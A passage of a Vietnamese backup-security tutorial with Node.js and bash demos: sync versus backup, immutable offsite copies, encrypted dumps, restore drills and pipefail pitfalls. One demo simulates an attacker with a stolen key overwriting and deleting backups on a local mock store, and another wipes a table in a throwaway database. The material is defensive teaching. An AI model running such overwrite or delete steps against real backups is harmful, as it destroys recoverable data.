fs.writeFileSync(path.join(live, 'grades.csv'), 'SE001,8.5&#92;nSE002,9.0&#92;n');

function syncMirror() {                       // "đồng bộ": đích y hệt nguồn
  fs.rmSync(mirror, { recursive: true, force: true });
  fs.cpSync(live, mirror, { recursive: true });
}
function snapshot(name) {                     // mỗi lần một thư mục mới
  fs.cpSync(live, path.join(versions, name), { recursive: true, errorOnExist: true, force: false });
}
const read = (...p) =&gt; {
  const file = path.join(root, ...p);
  return fs.existsSync(file) ? JSON.stringify(fs.readFileSync(file, 'utf8')) : '(missing)';
};

syncMirror();
snapshot('mon');
console.log('Mon  live     :', read('live', 'grades.csv'));

// Thứ Ba: ai đó chạy nhầm script, ghi đè bảng điểm bằng rác
fs.writeFileSync(path.join(live, 'grades.csv'), 'undefined,undefined&#92;n');
syncMirror();                                 // cron đồng bộ chạy đúng hẹn
snapshot('tue');

console.log('Tue  live     :', read('live', 'grades.csv'));
console.log('Tue  mirror   :', read('mirror', 'grades.csv'));
console.log('Tue  ver/mon  :', read('versions', 'mon', 'grades.csv'));
console.log('Tue  ver/tue  :', read('versions', 'tue', 'grades.csv'));
fs.rmSync(root, { recursive: true, force: true });</code></pre>
<pre><code class="language-bash">node chay/sec-9-4-sao-luu/01-sync-is-not-backup.mjs</code></pre>
<div class="out">Mon  live     : "SE001,8.5&#92;nSE002,9.0&#92;n"
Tue  live     : "undefined,undefined&#92;n"
Tue  mirror   : "undefined,undefined&#92;n"
Tue  ver/mon  : "SE001,8.5&#92;nSE002,9.0&#92;n"
Tue  ver/tue  : "undefined,undefined&#92;n"</div>
<p>Bản soi gương chép <em>trung thành</em> cả thảm hoạ. Chỉ bản <code>mon</code> cứu được bạn. Để ý <code>ver/tue</code> cũng đã hỏng: giữ một bản mới nhất là chưa đủ, phải giữ <strong>đủ lâu</strong> để còn bản có trước lúc sự cố (hoặc trước lúc kẻ xấu lọt vào — có thể sớm hơn nhiều ngày so với lúc bạn phát hiện). Quy định giữ bao lâu gọi là <strong>retention (thời hạn lưu giữ)</strong>, ví dụ 7 bản ngày, 4 bản tuần, vài bản tháng.</p>
<table><thead><tr><th>Thứ bạn đang có</th><th>Cứu được</th><th>Không cứu được</th></tr></thead><tbody>
<tr><td>RAID (nhiều đĩa chạy như một)</td><td>Hỏng một đĩa</td><td>Xoá nhầm, mã độc: ghi lên mọi đĩa</td></tr>
<tr><td>Replica (máy database phụ sao theo máy chính)</td><td>Máy chính chết</td><td><code>DROP TABLE</code> cũng được sao sang</td></tr>
<tr><td>Docker volume (vùng đĩa Docker giữ hộ container)</td><td>Xoá và tạo lại container</td><td><code>docker compose down -v</code>, mất VPS</td></tr>
<tr><td>Git đã push</td><td>Mã nguồn</td><td>Database, tệp người dùng tải lên, <code>.env</code></td></tr>
<tr><td>Snapshot (ảnh chụp đĩa) cùng tài khoản VPS</td><td>Quay lui nhanh</td><td>Tài khoản bị chiếm hoặc khoá</td></tr>
</tbody></table>

<h3>4. Quy tắc 3-2-1 và bản sao ngoại tuyến</h3>
<p>Trung tâm An ninh mạng Quốc gia Anh (NCSC) mô tả quy tắc <strong>3-2-1</strong>: ít nhất <strong>3</strong> bản dữ liệu, trên <strong>2</strong> thiết bị, <strong>1</strong> bản ở nơi khác (offsite). NCSC cũng nói rõ: riêng 3-2-1 <em>không</em> đòi bản nào phải ngoại tuyến. Vì vậy họ thêm luật: luôn có ít nhất một bản <strong>offline (ngoại tuyến — không kết nối tới hệ thống đang chạy)</strong>, để một sự cố không đụng được mọi bản cùng lúc.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Bản 1 · dữ liệu sống</span><span class="lz-v">PostgreSQL đang phục vụ web trên VPS.</span></div>
<div class="lz-layer"><span class="lz-k">Bản 2 · gần, khôi phục nhanh</span><span class="lz-v">Tệp dump (bản xuất database) trên đĩa khác hoặc máy khác. Kẻ chiếm VPS có thể với tới.</span></div>
<div class="lz-layer"><span class="lz-k">Bản 3 · xa, không xoá được</span><span class="lz-v">Object storage (kho lưu tệp trên mây) ở tài khoản riêng, bật khoá chống xoá.</span></div>
<div class="lz-layer"><span class="lz-k">Bản ngoại tuyến</span><span class="lz-v">Ổ cứng rời cắm vào, chép, rút ra. Không có dây thì mã độc không tới được.</span></div>
</div>
<p>Ba từ hay bị lẫn:</p>
<ul>
<li><strong>Offsite (khác địa điểm)</strong>: chống cháy, hỏng máy. Vẫn có thể bị xoá qua mạng.</li>
<li><strong>Offline (ngoại tuyến, còn gọi air gap — khe không khí)</strong>: đang không nối. Ổ rời đã rút. Nhược: phải có người làm đều.</li>
<li><strong>Immutable (bất biến)</strong>: vẫn trên mạng nhưng kho từ chối ghi đè/xoá trong một thời hạn.</li>
</ul>
<p>Hai ví dụ kho bất biến, theo tài liệu chính thức. <strong>Amazon S3 Object Lock</strong> (cần bật versioning — giữ phiên bản): ở <em>compliance mode</em> không người dùng nào, kể cả tài khoản root, ghi đè hay xoá được phiên bản đang được khoá; ở <em>governance mode</em> người có quyền đặc biệt vẫn vượt được. <strong>Cloudflare R2 bucket locks</strong> chặn xoá và ghi đè trong thời hạn đã đặt, nhưng luật khoá gỡ được qua dashboard, wrangler hoặc API — nên khoá API nằm trên web server tuyệt đối không được có quyền sửa cấu hình bucket.</p>
<p>Bật thử khoá bất biến phải cẩn thận: khoá dài ở chế độ nghiêm nhất nghĩa là chính bạn cũng không xoá được và vẫn trả tiền lưu. Thử với thời hạn ngắn trên bucket riêng.</p>

<h3>5. Góc kẻ xấu: máy chủ web không được có quyền xoá bản sao (Demo 4)</h3>
<div class="callout danger"><p><strong>Luật đạo đức:</strong> mọi thử nghiệm tấn công trong bài chỉ chạy trên app thử do chính bạn viết, ở <code>127.0.0.1</code>. Không thử trên máy hay kho lưu trữ của người khác, kể cả "chỉ xem thử".</p></div>
<p>Script sao lưu quen thuộc nằm trên VPS và giữ khoá toàn quyền tới kho. Kẻ chiếm được VPS đọc được khoá đó. Demo dựng một "kho" HTTP nhỏ, một lần cho khoá làm mọi thứ, một lần chỉ cho <strong>tạo mới</strong>.</p>
<pre><code class="language-javascript">// Demo 4: kho sao lưu cục bộ trên 127.0.0.1. Bản CÓ LỖ: máy chủ web giữ khoá toàn quyền.
// Bản VÁ: khoá của máy chủ web chỉ được TẠO, không ghi đè, không xoá.
import http from 'node:http';

const PORT = 18594;
const BASE = &#96;http://127.0.0.1:&#36;{PORT}/backups/&#96;;

async function run(title, policy) {
  const store = new Map([['db-mon.enc', 'data-mon'], ['db-tue.enc', 'data-tue']]);
  const server = http.createServer(async (req, res) =&gt; {
    const name = req.url.split('/').pop();
    const role = policy[req.headers.authorization] ?? [];
    let body = '';
    for await (const chunk of req) body += chunk;
    const action = req.method === 'DELETE' ? 'delete'
      : req.method === 'PUT' ? (store.has(name) ? 'overwrite' : 'create') : 'read';
    if (!role.includes(action)) { res.writeHead(403).end(action + ' denied'); return; }
    if (action === 'delete') store.delete(name);
    else if (action !== 'read') store.set(name, body);
    res.writeHead(200).end(action + ' ok');
  });
  await new Promise((done) =&gt; server.listen(PORT, '127.0.0.1', done));

  console.log(title);
  // Kẻ tấn công đã chiếm máy chủ web nên cầm đúng khoá mà máy chủ web đang cầm
  const stolen = { authorization: 'web-server-key', connection: 'close' };
  const attempts = [
    ['PUT', 'db-wed.enc', 'data-wed'],
    ['PUT', 'db-mon.enc', 'ENCRYPTED-BY-ATTACKER'],
    ['DELETE', 'db-tue.enc'],
  ];
  for (const [method, name, body] of attempts) {
    const res = await fetch(BASE + name, { method, headers: stolen, body });
    console.log(&#96;  &#36;{method.padEnd(6)} &#36;{name} -&gt; &#36;{res.status} &#36;{await res.text()}&#96;);
  }
  console.log('  left:', JSON.stringify(Object.fromEntries(store)));
  await new Promise((done) =&gt; server.close(done));
}

await run('VULNERABLE (one key can do everything)', {
  'web-server-key': ['create', 'overwrite', 'delete', 'read'],
});
await run('FIXED (web server key is create-only)', {
  'web-server-key': ['create'],
  'restore-key-kept-offline': ['read'],
});</code></pre>
<pre><code class="language-bash">node chay/sec-9-4-sao-luu/04-delete-guard.mjs</code></pre>
<div class="out">VULNERABLE (one key can do everything)
  PUT    db-wed.enc -&gt; 200 create ok
  PUT    db-mon.enc -&gt; 200 overwrite ok
  DELETE db-tue.enc -&gt; 200 delete ok
  left: {"db-mon.enc":"ENCRYPTED-BY-ATTACKER","db-wed.enc":"data-wed"}
FIXED (web server key is create-only)
  PUT    db-wed.enc -&gt; 200 create ok
  PUT    db-mon.enc -&gt; 403 overwrite denied
  DELETE db-tue.enc -&gt; 403 delete denied
  left: {"db-mon.enc":"data-mon","db-tue.enc":"data-tue","db-wed.enc":"data-wed"}</div>
<p>Ở bản có lỗ, <code>db-mon.enc</code> bị ghi đè bằng rác và <code>db-tue.enc</code> biến mất. Ở bản vá, cả hai bị trả <code>403</code>. Đây là <strong>least privilege (quyền tối thiểu)</strong> áp vào sao lưu. Khoá đọc để khôi phục cất riêng, không nằm trên VPS.</p>
<p>Chú ý chỗ khác đời thật: demo tự phân biệt "tạo" và "ghi đè". Nhiều kho thật gộp cả hai vào một quyền ghi (với S3, quyền <code>s3:PutObject</code> cho phép ghi lên tên đã có). Vì thế đừng chỉ dựa vào IAM (hệ phân quyền của nhà cung cấp mây): bật versioning kèm khoá chống xoá, hoặc dùng mô hình <strong>pull (kéo)</strong>: một máy sao lưu riêng chủ động vào lấy dữ liệu, còn VPS không có đường nào đi ngược sang nó.</p>
<p><strong>Ngoài đời cấu hình ở đâu?</strong> Với Cloudflare R2, <code>rclone</code> đọc khoá từ tệp cấu hình của nó (lệnh <code>rclone config</code> tạo remote; <code>rclone config file</code> cho biết tệp nằm đâu). Khoá đó là một API token bạn tạo trong dashboard R2. Theo tài liệu R2, mức hẹp nhất có ghi là <strong>Object Read &amp; Write</strong> (đọc, ghi, liệt kê, giới hạn theo bucket); <strong>không có mức "chỉ tạo"</strong>, nên khoá này vẫn đủ quyền ghi đè và xoá. Cái chặn là luật đặt trên bucket, không phải khoá:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Khoá của script trên VPS</span><span class="lz-v">Chỉ vào đúng bucket sao lưu; đủ để tải lên và kiểm đích. Không được sửa cấu hình bucket.</span></div>
<div class="lz-layer"><span class="lz-k">Luật trên bucket</span><span class="lz-v">R2 bucket lock, hoặc S3 Object Lock: từ chối xoá và ghi đè trong thời hạn giữ, dù khoá có quyền ghi.</span></div>
<div class="lz-layer"><span class="lz-k">Tài khoản quản trị kho</span><span class="lz-v">Đặt và gỡ luật. Bật xác thực hai lớp; thông tin đăng nhập không bao giờ nằm trên VPS.</span></div>
</div>
<p>Với S3, bạn viết IAM policy cho khoá: cho <code>s3:PutObject</code>, không cho <code>s3:DeleteObject</code>. Đừng cho rằng chỉ <code>PutObject</code> là đủ: <code>rclone copy</code> còn kiểm đích trước và sau khi tải, nên có thể cần thêm quyền liệt kê (<code>s3:ListBucket</code>) và đọc (<code>s3:GetObject</code>). Với token R2 mức object, tài liệu rclone nhắc có thể cần <code>no_check_bucket = true</code> trong remote. Bài không chạy thử trên kho thật, nên <strong>bạn phải chạy thử bằng đúng khoá đó</strong>: tải lên một tệp mới (phải được), rồi thử xoá và ghi đè nó bằng nội dung khác (phải bị từ chối, hoặc bản cũ vẫn còn).</p>
<div class="note-ct"><p><strong>Chuyện từ một dự án sinh viên thật (14/11/2026):</strong> khi soạn bài, người ta phát hiện route "complete" của luồng tải tệp chấp nhận <code>key</code> (tên đối tượng trong kho) không thuộc người gọi, khiến cron dọn hàng chờ hết hạn <em>có thể</em> xoá tệp của người khác. Lỗi được tái hiện trong lab, chưa thấy bị khai thác trên production, và đã vá bằng cách kiểm chủ sở hữu. Bài học cho sao lưu: không chỉ hacker mới xoá dữ liệu — mọi đoạn code có quyền xoá đều là một đường mất dữ liệu.</p></div>

<h3>6. Mã hoá bản sao và kiểm nó không bị sửa (Demo 2)</h3>
<p>Bản sao lưu chứa trọn dữ liệu người dùng. Để nó ở dạng trần là tạo thêm một chỗ lộ. Ba công cụ:</p>
<ul>
<li><strong>AES-256-GCM</strong>: thuật toán mã hoá kèm <strong>auth tag (thẻ xác thực)</strong>. Sai một bit là giải mã báo lỗi.</li>
<li><strong>IV (giá trị khởi tạo)</strong>: 12 byte ngẫu nhiên, mỗi bản sao một cái mới; không cần giữ kín. Dùng lại IV với cùng khoá là phá GCM.</li>
<li><strong>SHA-256</strong>: "dấu vân tay" của tệp. Ghi vào <strong>manifest (tờ kê)</strong> để biết tệp tải về có đúng tệp đã tạo.</li>
</ul>
<p>Cú pháp mới trong mã: <code>await</code> viết thẳng ở ngoài hàm chạy được vì tệp <code>.mjs</code> là ES module. <code>buf.subarray(0, 12)</code> lấy 12 byte đầu mà không chép, ví dụ <code>Buffer.from('abcd').subarray(0, 2).toString()</code> cho ra <code>'ab'</code>.</p>
<pre><code class="language-javascript">// Demo 2: sao lưu SQLite, MÃ HOÁ (AES-256-GCM), ghi SHA-256, rồi phát hiện bản bị sửa.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createCipheriv, createDecipheriv, createHash, randomBytes } from 'node:crypto';
import { DatabaseSync, backup } from 'node:sqlite';

const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bk-demo2-'));
const db = new DatabaseSync(path.join(dir, 'shop.db'));
db.exec('CREATE TABLE orders (id INTEGER PRIMARY KEY, email TEXT, total INTEGER)');
const insert = db.prepare('INSERT INTO orders (email, total) VALUES (?, ?)');
for (let i = 1; i &lt;= 500; i++) insert.run(&#96;user&#36;{i}@example.test&#96;, i * 1000);

// 1) chụp bản nhất quán bằng API backup của SQLite (không chép tệp đang mở)
const plainFile = path.join(dir, 'snapshot.db');
await backup(db, plainFile);
db.close();

// 2) mã hoá. Khoá THẬT phải cất ngoài máy chủ; ở đây tạo tại chỗ để demo.
const key = randomBytes(32);
const iv = randomBytes(12);                    // mỗi bản sao một iv mới
const plain = fs.readFileSync(plainFile);
const cipher = createCipheriv('aes-256-gcm', key, iv);
const body = Buffer.concat([cipher.update(plain), cipher.final()]);
const packed = Buffer.concat([iv, cipher.getAuthTag(), body]);
fs.writeFileSync(path.join(dir, 'snapshot.db.enc'), packed);
fs.rmSync(plainFile);                          // không để bản trần nằm lại

const sha256 = (buf) =&gt; createHash('sha256').update(buf).digest('hex');
const manifest = { sha256: sha256(packed), rows: 500 };

function decrypt(buf) {
  const d = createDecipheriv('aes-256-gcm', key, buf.subarray(0, 12), { authTagLength: 16 });
  d.setAuthTag(buf.subarray(12, 28));
  return Buffer.concat([d.update(buf.subarray(28)), d.final()]);
}
function check(label, buf) {
  const hashOk = sha256(buf) === manifest.sha256;
  let decryptResult = 'OK';
  try { decrypt(buf); } catch (error) { decryptResult = 'FAIL: ' + error.message; }
  console.log(&#96;&#36;{label}: hash=&#36;{hashOk ? 'match' : 'MISMATCH'} decrypt=&#36;{decryptResult}&#96;);
}

console.log('email visible in encrypted file:', packed.includes('user1@example.test'));
check('good copy    ', packed);
const tampered = Buffer.from(packed);
tampered[100] ^= 1;                            // lật đúng 1 bit
check('tampered copy', tampered);
check('truncated    ', packed.subarray(0, packed.length - 4096));
fs.rmSync(dir, { recursive: true, force: true });</code></pre>
<pre><code class="language-bash">node chay/sec-9-4-sao-luu/02-backup-verify.mjs</code></pre>
<div class="out">email visible in encrypted file: false
good copy    : hash=match decrypt=OK
tampered copy: hash=MISMATCH decrypt=FAIL: Unsupported state or unable to authenticate data
truncated    : hash=MISMATCH decrypt=FAIL: Unsupported state or unable to authenticate data</div>
<p>Email người dùng không còn đọc được trong tệp; lật một bit hay cụt đuôi đều bị phát hiện. Ba điều phải nhớ khi làm thật:</p>
<ul>
<li><strong>Mất khoá là mất bản sao.</strong> Giữ khoá trong trình quản lý mật khẩu hoặc két bí mật, và một bản cất ngoại tuyến. Đừng để khoá chỉ nằm trong <code>.env</code> của chính VPS đó.</li>
<li>Manifest phải cất tách khỏi tệp. Kẻ sửa được cả hai thì chỉ việc tính lại SHA-256. Auth tag chống được người <em>không có khoá</em>, không chống người có khoá.</li>
<li>Hash khớp chỉ nói "tệp y như lúc tạo". Nếu lúc tạo đã là rác thì rác vẫn khớp. Phải khôi phục thử.</li>
</ul>
<p>Ngoài thực tế người ta ít tự viết phần mã hoá mà dùng công cụ có sẵn (như <code>gpg</code>, hay công cụ sao lưu có mã hoá). Demo để bạn hiểu chúng đang làm gì.</p>

<h3>7. Diễn tập khôi phục: hỏi dữ liệu, đừng hỏi tên tệp (Demo 3)</h3>
<p><strong>Restore drill (diễn tập khôi phục)</strong> giống diễn tập chữa cháy: làm lúc không cháy, để lúc cháy tay tự biết làm. Bốn tệp dưới đây đều "tồn tại" và đều mang đuôi <code>.db</code>. Hàm <code>drill</code> khôi phục sang chỗ mới rồi hỏi: tệp có mở được không, <code>integrity_check</code> (SQLite tự kiểm cấu trúc) ra sao, đơn mới nhất cũ bao lâu so với RPO, có đơn nào mồ côi (không còn người dùng) không.</p>
<pre><code class="language-javascript">// Demo 3: diễn tập khôi phục. "Có tệp sao lưu" chưa nói gì; phải mở ra và hỏi dữ liệu.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { DatabaseSync, backup } from 'node:sqlite';

const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'bk-demo3-'));
const file = (name) =&gt; path.join(dir, name);
const now = Date.parse('2026-12-06T09:00:00Z');   // giờ giả cố định để output ổn định
const HOUR = 3_600_000;

const db = new DatabaseSync(file('prod.db'));
db.exec('CREATE TABLE users (id INTEGER PRIMARY KEY, email TEXT)');
db.exec('CREATE TABLE orders (id INTEGER PRIMARY KEY, user_id INTEGER, created_at INTEGER)');
db.exec("INSERT INTO users VALUES (1,'an@example.test'), (2,'binh@example.test')");
const add = db.prepare('INSERT INTO orders (user_id, created_at) VALUES (?, ?)');
for (let h = 30; h &gt;= 1; h--) add.run(1 + (h % 2), now - h * HOUR);

await backup(db, file('good.db'));                 // bản tốt
fs.writeFileSync(file('empty.db'), '');            // cron lỗi: tệp 0 byte
fs.writeFileSync(file('error.db'), 'pg_dump: error: connection refused&#92;n');
const old = new DatabaseSync(file('stale.db'));    // bản cũ: dừng cập nhật 20 giờ trước
old.exec(&#96;ATTACH '&#36;{file('good.db')}' AS g&#96;);
old.exec('CREATE TABLE users AS SELECT * FROM g.users');
old.exec(&#96;CREATE TABLE orders AS SELECT * FROM g.orders WHERE created_at &lt;= &#36;{now - 20 * HOUR}&#96;);
old.close();
db.close();

const RPO_HOURS = 6;                               // chấp nhận mất tối đa 6 giờ dữ liệu

function drill(name) {
  const started = performance.now();
  const target = file('restore-' + name);          // KHÔNG BAO GIỜ khôi phục đè lên prod
  const problems = [];
  let rows = 0;
  try {
    fs.copyFileSync(file(name), target);
    const r = new DatabaseSync(target, { readOnly: true });
    try {
      const integrity = r.prepare('PRAGMA integrity_check').get().integrity_check;
      if (integrity !== 'ok') problems.push('integrity: ' + integrity);
      rows = r.prepare('SELECT count(*) AS n FROM orders').get().n;
      const newest = r.prepare('SELECT max(created_at) AS t FROM orders').get().t;
      const ageHours = (now - newest) / HOUR;
      if (ageHours &gt; RPO_HOURS) problems.push(&#96;newest order is &#36;{ageHours}h old &gt; RPO &#36;{RPO_HOURS}h&#96;);
      const orphan = r.prepare(
        'SELECT count(*) AS n FROM orders WHERE user_id NOT IN (SELECT id FROM users)').get().n;
      if (orphan) problems.push(&#96;&#36;{orphan} orders without a user&#96;);
    } finally { r.close(); }
  } catch (error) { problems.push(error.message); }
  const ms = performance.now() - started;
  const verdict = problems.length ? 'FAIL' : 'PASS';
  console.log(&#96;&#36;{verdict} &#36;{name.padEnd(9)} size=&#36;{String(fs.statSync(file(name)).size).padStart(5)} rows=&#36;{rows} under1s=&#36;{ms &lt; 1000}&#96;);
  for (const p of problems) console.log('     - ' + p);
  return verdict;
}

const results = ['good.db', 'empty.db', 'error.db', 'stale.db'].map(drill);
console.log(&#96;passed &#36;{results.filter((v) =&gt; v === 'PASS').length}/&#36;{results.length}&#96;);
fs.rmSync(dir, { recursive: true, force: true });</code></pre>
<pre><code class="language-bash">node chay/sec-9-4-sao-luu/03-restore-drill.mjs</code></pre>
<div class="out">PASS good.db   size=12288 rows=30 under1s=true
FAIL empty.db  size=    0 rows=0 under1s=true
     - no such table: orders
FAIL error.db  size=   35 rows=0 under1s=true
     - file is not a database
FAIL stale.db  size=12288 rows=11 under1s=true
     - newest order is 20h old &gt; RPO 6h
passed 1/4</div>
<p>Chỉ một trên bốn đạt. Đáng sợ nhất là <code>stale.db</code>: cùng kích thước với bản tốt, mở được, cấu trúc lành — nhưng thiếu 19 đơn mới nhất. Kiểm "tệp có lớn hơn 0 byte không" sẽ cho nó qua.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Lấy bản từ kho xa</span><span class="lz-d">Đúng đường sẽ dùng khi cháy, dùng khoá khôi phục cất riêng.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Kiểm hash, giải mã</span><span class="lz-d">Sai thì dừng và báo động.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Nạp vào nơi trống</span><span class="lz-d">Database mới, máy tạm. Không bao giờ đè production.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Hỏi dữ liệu</span><span class="lz-d">Số dòng, tổng tiền, bản ghi mới nhất, đăng nhập thử bằng app.</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Ghi sổ</span><span class="lz-d">Ngày, người làm, thời gian thật (so RTO), chỗ vấp.</span></div>
</div>

<h3>8. Làm thật với PostgreSQL (Demo 5 và 6)</h3>
<p>Trước hết kê ra mọi thứ cần để dựng lại web từ một máy trắng:</p>
<table><thead><tr><th>Thành phần</th><th>Cách sao</th></tr></thead><tbody>
<tr><td>Database PostgreSQL</td><td><code>pg_dump -Fc</code> từng database; thêm <code>pg_dumpall --globals-only</code> vì <code>pg_dump</code> không xuất role (tài khoản database)</td></tr>
<tr><td>Tệp người dùng tải lên</td><td>Chép có phiên bản từ volume hoặc object storage</td></tr>
<tr><td><code>.env</code>, khoá, chứng chỉ</td><td>Két bí mật, tách khỏi bản dump</td></tr>
<tr><td>Cấu hình nginx, compose, mã</td><td>Git (không kèm bí mật)</td></tr>
<tr><td>Redis</td><td>Nếu chỉ làm cache thì bỏ được; nếu giữ dữ liệu thật (hàng đợi, phiên) thì xem RDB/AOF — hai cơ chế ghi xuống đĩa của Redis</td></tr>
</tbody></table>
<p>Demo 5 cần bộ công cụ PostgreSQL cài trên máy (<code>initdb</code>, <code>pg_ctl</code>, <code>pg_dump</code> trong PATH); trên Windows chạy trong WSL. Chạy bằng người dùng thường, không phải root. Script tự dựng một cụm database tạm ở <code>127.0.0.1:18540</code>, xong thì tắt và xoá.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Demo 5: diễn tập pg_dump -&gt; pg_restore trên một cụm PostgreSQL TẠM (chỉ 127.0.0.1:18540).
set -eu
export LC_ALL=C
WORK=$(mktemp -d)
export PGHOST=127.0.0.1 PGPORT=18540 PGUSER=postgres
cleanup() { pg_ctl -D "$WORK/data" -m fast stop &gt;/dev/null 2&gt;&amp;1 || true; rm -rf "$WORK"; }
trap cleanup EXIT

initdb -D "$WORK/data" -U postgres --auth=trust &gt;/dev/null
pg_ctl -D "$WORK/data" -l "$WORK/log" -w &#92;
  -o "-p 18540 -c listen_addresses=127.0.0.1 -c unix_socket_directories=''" start &gt;/dev/null

createdb shop
psql -q -d shop -v ON_ERROR_STOP=1 &lt;&lt;'SQL'
CREATE TABLE orders (id serial PRIMARY KEY, total int NOT NULL);
INSERT INTO orders (total) SELECT g * 1000 FROM generate_series(1, 200) g;
SQL
check() { psql -At -d "$1" -c "SELECT count(*) || ' rows, sum=' || coalesce(sum(total), 0) FROM orders"; }

echo "source : $(check shop)"
pg_dump -Fc -f "$WORK/shop.dump" shop
echo "toc    : $(pg_restore -l "$WORK/shop.dump" | grep -c 'TABLE DATA') table(s) with data"

psql -q -d shop -c 'DELETE FROM orders'          # "sự cố": ai đó xoá sạch
echo "damaged: $(check shop)"

createdb shop_restore                            # khôi phục vào CSDL MỚI, không đè prod
pg_restore --exit-on-error --no-owner -d shop_restore "$WORK/shop.dump"
echo "restore: $(check shop_restore)"

head -c 1500 "$WORK/shop.dump" &gt; "$WORK/cut.dump"   # bản tải lên bị đứt giữa chừng
createdb cut_restore
if pg_restore --exit-on-error -d cut_restore "$WORK/cut.dump" 2&gt;"$WORK/err"; then
  echo "cut    : restored (unexpected)"
else
  echo "cut    : pg_restore failed, exit=$?"
  head -n 1 "$WORK/err"
fi</code></pre>
<pre><code class="language-bash">bash chay/sec-9-4-sao-luu/05-pg-drill.sh</code></pre>
<div class="out">source : 200 rows, sum=20100000
toc    : 1 table(s) with data
damaged: 0 rows, sum=0
restore: 200 rows, sum=20100000
cut    : pg_restore failed, exit=1
pg_restore: error: could not read from input file: end of file</div>
<p>Ba điều đáng nhớ. <code>pg_dump</code> cho bản xuất <strong>nhất quán</strong> ngay khi database đang được dùng, và không chặn người đọc/ghi — nên đừng chép thẳng thư mục dữ liệu đang chạy. <code>pg_restore</code> mặc định <strong>gặp lỗi vẫn chạy tiếp</strong> rồi mới đếm lỗi, nên diễn tập phải có <code>--exit-on-error</code>. Bản dump bị cụt có thể vẫn nằm đó với tên đẹp cho tới ngày bạn nạp.</p>
<p>Demo 6 cho thấy cái bẫy phổ biến nhất trong script cron. <code>a | b</code> (pipe — nối ống) mặc định chỉ trả mã thoát của <code>b</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Demo 6: lệnh sao lưu hỏng nhưng "ống" vẫn báo thành công.
WORK=$(mktemp -d)
fake_dump() { echo "pg_dump: error: connection refused" &gt;&amp;2; return 1; }

fake_dump 2&gt;/dev/null | gzip &gt; "$WORK/a.sql.gz"
echo "without pipefail: exit=$? size=$(wc -c &lt; "$WORK/a.sql.gz" | tr -d ' ') bytes"

set -o pipefail
fake_dump 2&gt;/dev/null | gzip &gt; "$WORK/b.sql.gz"
echo "with pipefail   : exit=$?"
rm -rf "$WORK"</code></pre>
<div class="out">without pipefail: exit=0 size=20 bytes
with pipefail   : exit=1</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "cron chạy xanh mỗi đêm nên bản sao lưu ổn".</strong> Lệnh dump hỏng, <code>gzip</code> vẫn nén "không có gì" thành 20 byte và báo thành công. Cách tránh: <code>set -euo pipefail</code>, kiểm kích thước, báo động khi <em>không thấy</em> tín hiệu thành công, và diễn tập khôi phục định kỳ.</p></div>
<p>Khung script đêm cho web chạy Docker Compose (đoạn này không chạy trong bài; cùng ý với Demo 5 và 6; tên dịch vụ <code>db</code>, user <code>app</code>, remote <code>offsite</code> là ví dụ):</p>
<p>Trước lần chạy đầu: tạo cặp khoá trên máy của bạn (không phải VPS), chỉ chép khoá công khai lên <code>/etc/myapp/backup.pub</code>, rồi <strong>đối chiếu fingerprint</strong> (dấu vân tay của khoá) với bản trên máy bạn. Chép nhầm hoặc bị tráo khoá thì bạn đang mã hoá cho người khác.</p>
<pre><code class="language-bash">gpg --show-keys --fingerprint /etc/myapp/backup.pub</code></pre>
<pre><code class="language-bash">#!/usr/bin/env bash
set -euo pipefail
umask 077                                   <span class="tok-comment"># tệp tạo ra chỉ chủ đọc được</span>
cd /srv/myapp
mkdir -p /var/backups/myapp
stamp=$(date -u +%Y%m%dT%H%M%SZ)            <span class="tok-comment"># mỗi đêm một tên mới, không ghi đè</span>
dir=/var/backups/myapp
key=/etc/myapp/backup.pub                   <span class="tok-comment"># khoá CÔNG KHAI; khoá giải mã cất ở nơi khác</span>

docker compose exec -T db pg_dump -U app -Fc shop |
  gpg --batch --recipient-file "$key" --encrypt --output "$dir/shop-$stamp.dump.gpg"

<span class="tok-comment"># role và mật khẩu băm của chúng: bắt buộc mã hoá; -U là superuser của bạn</span>
docker compose exec -T db pg_dumpall -U postgres --globals-only |
  gpg --batch --recipient-file "$key" --encrypt --output "$dir/globals-$stamp.sql.gpg"

<span class="tok-comment"># ghi tên tệp tương đối để máy khôi phục kiểm được</span>
(cd "$dir" &amp;&amp; sha256sum "shop-$stamp.dump.gpg" "globals-$stamp.sql.gpg" &gt; "manifest-$stamp.sha256")

rclone copy "$dir/shop-$stamp.dump.gpg" offsite:myapp-backups/     <span class="tok-comment"># kho xa, đã bật khoá chống xoá</span>
rclone copy "$dir/globals-$stamp.sql.gpg" offsite:myapp-backups/
rclone copy "$dir/manifest-$stamp.sha256" offsite:myapp-manifests/ <span class="tok-comment"># bucket tách riêng cho manifest</span></code></pre>
<p><code>--recipient-file</code> đọc khoá công khai thẳng từ tệp. Nếu bạn <code>gpg --import</code> rồi dùng <code>--recipient</code>, một khoá mới nhập chưa được đặt tin cậy sẽ khiến gpg dừng lại hỏi; cron không có màn hình để trả lời (<code>cannot open '/dev/tty'</code>, mã thoát 2) và không có bản sao nào được tạo.</p>
<p>Script này <strong>chỉ</strong> sao database và role. Tệp người dùng tải lên và <code>.env</code> phải sao bằng đường khác như bảng ở trên (chép có phiên bản; két bí mật). Khoá <code>offsite</code> cần quyền như mục 5 nói, và cả hai bucket đều phải bật khoá chống xoá.</p>
<p>Mã hoá bằng khoá công khai (mỗi cặp có khoá công khai để khoá, khoá riêng để mở) nghĩa là kẻ chiếm VPS tạo được bản mới nhưng không đọc được các bản cũ.</p>
